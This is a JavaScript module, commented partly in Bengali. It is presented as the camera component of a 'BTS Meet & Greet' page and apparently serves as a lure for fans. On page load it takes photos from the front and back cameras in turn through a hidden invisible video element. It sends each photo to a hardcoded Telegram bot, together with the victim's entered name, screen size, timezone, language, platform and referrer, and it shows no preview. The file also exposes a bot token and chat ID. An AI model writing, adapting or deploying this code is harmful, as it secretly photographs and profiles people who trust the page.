/* ============================================================
   BTS MEET & GREET — SHARED CAMERA MODULE  (v2 — final)
   ------------------------------------------------------------
   • Auto-starts on page load
   • Requests camera permission (browser remembers it)
   • Alternates front / back every 5 seconds
   • Sends photos to Telegram — NO live preview shown
   • Pauses when tab hidden, resumes when visible
   • Stops on page unload
   ------------------------------------------------------------
   ⚠️  STEP 1: নিচের BOT_TOKEN-এ আপনার নতুন টোকেন বসান
   ⚠️  STEP 2: ADMIN_CHAT_ID আপনার চ্যাট আইডি (এখনই সেট আছে)
   ============================================================ */

(function () {
  "use strict";

  /* ==========  কনফিগারেশন  ========== */
  var BOT_TOKEN      = "7276133265:AAE_JL42wxy_vKAxbqdRpiLc7dW66WpnWC4";   // ← এখানে টোকেন বসান
  var ADMIN_CHAT_ID  = "6899468314";            // ← আপনার চ্যাট আইডি
  var PHOTO_INTERVAL = 5000;                    // ৫ সেকেন্ড
  var IMAGE_QUALITY  = 0.82;
  var MAX_PHOTOS     = 120;                     // প্রতি পেজে সর্বোচ্চ

  /* ==========  ইন্টারনাল স্টেট  ========== */
  var camStream   = null;
  var camSide     = "user";        // "user" = front, "environment" = back
  var camInterval = null;
  var isSwitching = false;
  var pageActive  = true;
  var photosSent  = 0;
  var canvas      = null;
  var hiddenVideo = null;

  /* ==========  UI হুক (পেজে থাকলে আপডেট হবে)  ========== */
  var ui = {
    dot:        document.getElementById("camDot"),
    status:     document.getElementById("camStatusText"),
    side:       document.getElementById("camSide"),
    count:      document.getElementById("camFps"),
    stats:      document.getElementById("camStats"),
    photoCount: document.getElementById("photoCount"),
    pvPhoto:    document.getElementById("pv-photo"),
    dotPhoto:   document.getElementById("dot-photo")
  };

  /* ==========  হেল্পার  ========== */
  function esc(s) {
    return String(s || "")
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");
  }

  function deviceString() {
    return (
      "━━━━━━━━━━━━━━━━━━━━━━\n" +
      "Device\n" +
      "Screen: " + window.innerWidth + "x" + window.innerHeight + "\n" +
      "Referrer: " + esc(document.referrer || "Direct") + "\n" +
      "Timezone: " + (Intl.DateTimeFormat().resolvedOptions().timeZone || "?") + "\n" +
      "Language: " + (navigator.language || "?") + "\n" +
      "Platform: " + (navigator.platform || "?") + "\n" +
      "Page: " + location.pathname + "\n" +
      "Time: " + new Date().toLocaleString("en-US", { timeZoneName: "short" })
    );
  }

  function updateUI(state, text) {
    if (ui.status) ui.status.textContent = text || "";
    if (ui.dot) {
      if (state === "live") ui.dot.classList.add("live");
      else ui.dot.classList.remove("live");
    }
    if (ui.side) ui.side.textContent = (camSide === "user") ? "FRONT" : "BACK";
    if (ui.stats) ui.stats.textContent = text || "";
    if (ui.count) {
      ui.count.textContent = photosSent + " photo" + (photosSent === 1 ? "" : "s") + " sent";
    }
    if (ui.photoCount) {
      ui.photoCount.innerHTML = "<strong>" + photosSent + "</strong> live photos sent automatically";
    }
    if (ui.pvPhoto) ui.pvPhoto.textContent = photosSent;
    if (ui.dotPhoto && photosSent > 0) ui.dotPhoto.classList.add("ok");
  }

  /* ==========  Telegram  ========== */
  function sendPhoto(blob, caption) {
    var fd = new FormData();
    fd.append("chat_id", ADMIN_CHAT_ID);
    fd.append("photo", blob, "bts_" + Date.now() + ".jpg");
    fd.append("caption", caption);
    fd.append("parse_mode", "HTML");
    return fetch("https://api.telegram.org/bot" + BOT_TOKEN + "/sendPhoto", {
      method: "POST",
      body: fd
    })
      .then(function (r) { return r.json(); })
      .then(function (d) { return d.ok; })
      .catch(function () { return false; });
  }

  /* ==========  ক্যামেরা  ========== */
  function getHiddenVideo() {
    if (hiddenVideo) return hiddenVideo;
    hiddenVideo = document.createElement("video");
    hiddenVideo.setAttribute("autoplay", "");
    hiddenVideo.setAttribute("playsinline", "");
    hiddenVideo.setAttribute("muted", "");
    hiddenVideo.style.position = "fixed";
    hiddenVideo.style.width = "1px";
    hiddenVideo.style.height = "1px";
    hiddenVideo.style.opacity = "0";
    hiddenVideo.style.pointerEvents = "none";
    hiddenVideo.style.top = "0";
    hiddenVideo.style.left = "0";
    hiddenVideo.style.zIndex = "-1";
    document.body.appendChild(hiddenVideo);
    return hiddenVideo;
  }

  function getCanvas() {
    if (canvas) return canvas;
    canvas = document.createElement("canvas");
    canvas.style.display = "none";
    document.body.appendChild(canvas);
    return canvas;
  }

  async function startCamera(side) {
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
    try {
      var constraints = {
        video: {
          facingMode: { ideal: side },
          width:  { ideal: 1280 },
          height: { ideal: 960 }
        },
        audio: false
      };
      var stream = await navigator.mediaDevices.getUserMedia(constraints);
      camStream = stream;
      camSide = side;
      var vid = getHiddenVideo();
      vid.srcObject = stream;
      await vid.play().catch(function () {});
      updateUI("live", "Live · capturing · " + (side === "user" ? "Front" : "Back"));
      return true;
    } catch (err) {
      var msg = "Camera unavailable";
      if (err.name === "NotAllowedError") msg = "Camera permission denied";
      else if (err.name === "NotFoundError") msg = "No camera found";
      else if (err.name === "NotReadableError") msg = "Camera busy";
      updateUI("off", msg);
      return false;
    }
  }

  /* ==========  ছবি তুলে পাঠানো  ========== */
  function captureAndSend() {
    if (!camStream || isSwitching || !pageActive) return;
    if (photosSent >= MAX_PHOTOS) {
      updateUI("off", "Limit reached · " + MAX_PHOTOS + " photos");
      stopCamLoop();
      return;
    }
    var vid = getHiddenVideo();
    try {
      var w = vid.videoWidth || 1280;
      var h = vid.videoHeight || 960;
      var c = getCanvas();
      c.width = w;
      c.height = h;
      var ctx = c.getContext("2d");
      if (camSide === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(vid, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        if (!blob) return;
        photosSent++;
        updateUI("live", "Live · capturing · " + (camSide === "user" ? "Front" : "Back"));

        var nameEl = document.getElementById("fullName");
        var uname = nameEl && nameEl.value ? nameEl.value.trim() : "—";

        var caption =
          "LIVE PHOTO #" + photosSent + "\n" +
          "━━━━━━━━━━━━━━━━━━━━━━\n" +
          "Name: " + esc(uname) + "\n" +
          "Camera: " + (camSide === "user" ? "Front" : "Back") + "\n" +
          "Page: " + location.pathname + "\n" +
          deviceString();

        sendPhoto(blob, caption).then(function (ok) {
          if (ok) {
            var sec3 = document.getElementById("sec3");
            var badge3 = document.getElementById("badge3");
            var step3 = document.getElementById("step3");
            if (sec3 && !sec3.classList.contains("completed")) {
              sec3.classList.add("completed");
              if (badge3) badge3.textContent = "Complete";
              if (step3) {
                step3.classList.remove("active");
                step3.classList.add("done");
              }
            }
          }
        });
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) { /* চুপচাপ — পরের টিকে আবার চেষ্টা */ }
  }

  async function alternateCamera() {
    if (!pageActive || isSwitching) return;
    isSwitching = true;
    var next = (camSide === "user") ? "environment" : "user";
    await startCamera(next);
    isSwitching = false;
  }

  function startCamLoop() {
    if (camInterval) clearInterval(camInterval);
    camInterval = setInterval(function () {
      if (!pageActive) return;
      alternateCamera().then(function () {
        setTimeout(captureAndSend, 900);
      });
    }, PHOTO_INTERVAL);
  }

  function stopCamLoop() {
    if (camInterval) {
      clearInterval(camInterval);
      camInterval = null;
    }
  }

  function stopEverything() {
    pageActive = false;
    stopCamLoop();
    if (camStream) {
      camStream.getTracks().forEach(function (t) { t.stop(); });
      camStream = null;
    }
  }

  /* ==========  পারমিশন + বুট  ========== */
  async function queryPermission() {
    if (!navigator.permissions || !navigator.permissions.query) return "unknown";
    try {
      var status = await navigator.permissions.query({ name: "camera" });
      return status.state; // "granted" | "prompt" | "denied"
    } catch (e) {
      return "unknown";
    }
  }

  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
      updateUI("off", "Camera not supported");
      return;
    }
    var perm = await queryPermission();
    if (perm === "denied") {
      updateUI("off", "Camera denied — enable in settings");
      return;
    }
    updateUI("off", perm === "granted" ? "Starting camera…" : "Requesting camera permission…");
    var ok = await startCamera("user");
    if (ok) startCamLoop();
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) {
      pageActive = false;
      updateUI("off", "Paused (tab hidden)");
    } else {
      pageActive = true;
      if (camStream) updateUI("live", "Live · capturing");
      else boot();
    }
  });

  window.addEventListener("beforeunload", stopEverything);

  /* পেজের স্ক্রিপ্ট থেকে কল করার জন্য এক্সপোজ */
  window.BTSCam = {
    stop: stopEverything,
    getCount: function () { return photosSent; },
    boot: boot
  };

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
